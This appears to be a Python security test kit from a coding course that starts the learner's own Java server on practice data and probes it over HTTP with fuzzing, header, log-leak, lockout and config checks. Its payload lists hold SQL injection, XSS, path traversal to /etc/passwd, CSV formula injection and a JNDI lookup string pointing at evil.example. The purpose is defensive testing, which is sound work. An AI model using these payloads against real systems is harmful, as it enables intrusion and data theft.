"""Security kit (Level 11 Guardian): starts your real server on a copy of the practice data and attacks it over HTTP, the way
security tools (OWASP ZAP, Burp, a fuzzer) do. Your app stays Java; this file only tests it from the outside.
Each check returns plain numbers, so tools/sec_check.py, your day scripts and CI all read the same result."""
import http.client
import json
import os
import random
import re
import sys
import urllib.parse

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
from tools import perfkit as P   # noqa: E402

HEADERS = ["X-Frame-Options", "Content-Security-Policy", "Referrer-Policy", "Permissions-Policy", "Strict-Transport-Security"]
PAYLOADS = ["' OR '1'='1", "1; DROP TABLE answers", '=HYPERLINK("http://evil.example")', "+1+1", "@SUM(A1)", "<script>alert(1)</script>",
            "../../etc/passwd", "${jndi:ldap://evil.example/a}", "{{7*7}}", "\u0000\u202e"]
HTML = ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "\"><svg onload=alert(1)>", "<iframe src=//evil.example>", "javascript:alert(1)"]
TRACE = re.compile(r"Exception|\tat |\.java:\d|dart:[a-z]|Traceback|StackTrace|#0 ")


def start(name="sec"):
    """Your server on a copy of the practice data. Returns (process, base_url, key). TRUST_PROXY=1 lets the lockout check
    call from 2 practice addresses (X-Forwarded-For), the way a host's proxy passes the caller on."""
    os.environ["TRUST_PROXY"] = "1"
    try:
        return P.start(name)
    finally:
        os.environ.pop("TRUST_PROXY", None)


stop = P.stop


def call(base, method, path, body=None, key=None, headers=None):
    """One raw HTTP call; body is sent as given (broken JSON too). Returns (status, text, headers in lower case); 0 = no answer."""
    u = urllib.parse.urlsplit(base)
    c = http.client.HTTPConnection(u.hostname, u.port, timeout=20)
    h = {"Accept-Encoding": "identity", **(headers or {})}
    if key:
        h["X-API-Key"] = key
    if body is not None:
        h["Content-Type"] = "application/json"
    try:
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        return r.status, r.read().decode("utf-8", "replace"), {k.lower(): v for k, v in r.getheaders()}
    except (OSError, http.client.HTTPException) as e:
        return 0, f"no answer ({type(e).__name__})", {}
    finally:
        c.close()


def routes(base):
    """[(method, path, needs key, what it does)] from GET /api/docs: the docs come from the code, so none is missed."""
    st, text, _ = call(base, "GET", "/api/docs")
    return [(r["method"], r["path"], bool(r["key"]), r["does"]) for r in json.loads(text)["routes"]]


def sample():
    """One valid input of your set (the oldest practice answer)."""
    P.ensure()
    with open(os.path.join(P.PERF, "answers.jsonl"), encoding="utf-8") as f:
        return json.loads(f.readline())["input"]


def twice(obj):
    """The same JSON object with every key twice: {"a":1,"a":1}."""
    one = json.dumps(obj, separators=(",", ":"))
    return one[:-1] + "," + one[1:]


BAD_BODIES = [b"", b"null", b"[1,2,3]", b'"text"', b"{", b"\xff\xfe\x00", b'{"a":' + b"9" * 400 + b"}", json.dumps({"x": "A" * 5000}).encode(),
              json.dumps({"x": {"y": [1, {"z": None}]}}).encode(), b'[{"a":1},null,"a"]', b'{"q":null}', b"[[[[[[[[[[[[[[[[1]]]]]]]]]]]]]]]]"]
BAD_QUERY = ["limit=abc", "limit=-1", "limit=99999999999999999999", "label=%27+OR+%271%27%3D%271", "id=0", "id=-3", "id=abc", "from=zz&to=yy",
             "from=1&to=99999999999", "q=%3Cscript%3E", "label=" + "x" * 3000, "limit=", "a=1&a=2", "%zz=1", "from=-5&to=-1"]


FUZZER = {"X-Forwarded-For": "10.8.0.1"}   # the fuzzer's own practice address: its wrong keys never lock your checks out


def fuzz(base, key, n=300, seed=1):
    """n broken requests over every route. Returns [(method, path, what was sent)] that got a 500 or no answer at all."""
    rs = routes(base); rnd = random.Random(seed); bad = []
    for i in range(n):
        m, p, need, _ = rs[i % len(rs)]
        body = rnd.choice(BAD_BODIES); qs = rnd.choice(BAD_QUERY)
        k = (key if rnd.random() < 0.8 else "cbk_wrong") if need or rnd.random() < 0.5 else None
        st, text, _ = call(base, m, p + "?" + qs, body=body if m == "POST" else None, key=k, headers=FUZZER)
        if st in (0, 500):   # 503 from /ready = "not ready yet", a planned answer
            bad.append((m, p, f"{st}: body {body[:30]!r} query {qs[:30]}"))
    return bad


def dupkeys(base, key):
    """[(route, accepted)] for bodies that hold a key twice. Accepted = the app quietly kept one of the two values."""
    t = twice(sample())
    st, text, _ = call(base, "POST", "/api/predict", t.encode(), key)
    sb, tb, _ = call(base, "POST", "/api/batch", ("[" + t + "]").encode(), key)
    return [("POST /api/predict", st == 200), ("POST /api/batch", sb == 200 and '"done":1' in tb.replace(" ", ""))]


def inject(base, key):
    """Every payload in every field of /api/predict and /api/batch. Returns (sent, accepted, risky CSV cells in the export)."""
    s = sample(); sent = accepted = 0
    for bad in PAYLOADS:
        for f in s:
            st, _, _ = call(base, "POST", "/api/predict", json.dumps({**s, f: bad}).encode(), key); sent += 1; accepted += st == 200
        st, text, _ = call(base, "POST", "/api/batch", json.dumps([{**s, next(iter(s)): bad}]).encode(), key); sent += 1
        accepted += st == 200 and '"done":1' in text.replace(" ", "")
    st, csv, _ = call(base, "GET", "/api/export.csv", key=key)
    risky = [c for line in csv.splitlines()[1:] for c in line.split(",") if c[:1] in "=+@" or c[:2] in ('"=', '"+', '"@', '"-') or (c[:1] == "-" and not c[1:].replace(".", "").isdigit())]
    return sent, accepted, len(risky)


def html(base):
    """Script payloads typed into every form field (GET /check). Returns (sent, came back as live HTML)."""
    fields = list(sample()); sent = live = 0
    for bad in HTML:
        for f in fields:
            st, text, _ = call(base, "GET", "/check?" + urllib.parse.urlencode({f: bad})); sent += 1; live += bad in text
    st, page, _ = call(base, "GET", "/")
    return sent, live + any(b in page for b in HTML)


def headers(base):
    """Returns (headers missing on any of 4 answers, Cache-Control of an API answer)."""
    miss = set()
    for p in ("/", "/health", "/api/stats", "/nothing-here"):
        h = call(base, "GET", p)[2]
        miss |= {n for n in HEADERS if n.lower() not in h}
    return sorted(miss), call(base, "GET", "/api/stats")[2].get("cache-control", "")


def strangers(base, key):
    """Public GET routes called without a key. Returns (routes checked, routes that showed an input, your key still sees inputs)."""
    pub = [p for m, p, need, _ in routes(base) if m == "GET" and not need and p.startswith("/api/")]
    q = "?limit=5&id=1&from=1&to=5"
    leak = [p for p in pub if '"input"' in call(base, "GET", p + q)[1]]
    return len(pub), leak, '"input"' in call(base, "GET", "/api/answer?id=1", key=key)[1]


def logs(base, key, name="sec"):
    """6 calls that fail on purpose. Returns (error answers, answers with a stack trace, log lines, log lines with a key in them)."""
    wrong = "cbk_" + "wrong" * 4
    errs = [call(base, "GET", "/api/recent", key=wrong), call(base, "POST", "/api/predict", b"{", key), call(base, "GET", "/nothing-here"),
            call(base, "GET", "/api/answer?id=abc"), call(base, "POST", "/api/predict", b"[" + b"1," * 3000 + b"1]", key), call(base, "GET", "/api/range?from=zz")]
    traced = sum(1 for st, text, _ in errs if TRACE.search(text))
    path = os.path.join(P.ROOT, "data", name, "app.log")
    lines = open(path, encoding="utf-8").read().splitlines() if os.path.exists(path) else []
    return len(errs), traced, len(lines), sum(1 for l in lines if key in l or wrong in l)


def lockout(base, key):
    """11 wrong keys from one address, then the right key from it and from another one.
    Returns (11 answers, right key from the same address, right key from another address). Run it last: it locks 10.9.0.1 out."""
    a, b = {"X-Forwarded-For": "10.9.0.1"}, {"X-Forwarded-For": "10.9.0.2"}
    got = [call(base, "GET", "/api/recent", key=f"cbk_wrong_{i}", headers=a)[0] for i in range(11)]
    return got, call(base, "GET", "/api/recent", key=key, headers=a)[0], call(base, "GET", "/api/recent", key=key, headers=b)[0]


def config():
    """4 config checks: [(what, ok)]."""
    import subprocess
    env = open(os.path.join(ROOT, ".env.example"), encoding="utf-8").read().splitlines() if os.path.exists(os.path.join(ROOT, ".env.example")) else []
    dock = open(os.path.join(ROOT, "Dockerfile"), encoding="utf-8").read() if os.path.exists(os.path.join(ROOT, "Dockerfile")) else ""
    ign = open(os.path.join(ROOT, ".gitignore"), encoding="utf-8").read().split() if os.path.exists(os.path.join(ROOT, ".gitignore")) else []
    scan = subprocess.run([sys.executable, os.path.join(ROOT, "tools", "secret_scan.py")], capture_output=True, text=True)
    users = re.findall(r"(?m)^USER\s+(\S+)", dock)
    return [("no secret in the code (tools/secret_scan.py)", scan.returncode == 0),
            (".env.example lists names only", bool(env) and all(l.endswith("=") for l in env if l.strip() and not l.startswith("#"))),
            ("the container does not run as root", bool(users) and users[-1] not in ("root", "0")),
            (".env never goes to git (.gitignore)", ".env" in ign)]
